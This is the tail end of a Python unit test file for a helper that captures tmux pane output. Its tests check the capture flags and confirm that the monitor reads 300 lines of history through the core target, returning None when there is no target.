        cli_wedge.capture_pane("/s", "=x:0", runner=run)
        self.assertNotIn("-S", seen[1][3:])

    def test_the_monitor_reads_history_through_the_core_target(self):
        with mock.patch.object(M.cli_wedge, "core_target", return_value="=x:0"), \
                mock.patch.object(M.cli_wedge, "capture_pane", return_value="long") as cap:
            self.assertEqual(M.capture_history("/s", "x"), "long")
            self.assertEqual(cap.call_args.kwargs["history"], 300)
        with mock.patch.object(M.cli_wedge, "core_target", return_value=None):
            self.assertIsNone(M.capture_history("/s", "x"))


if __name__ == "__main__":
    unittest.main()
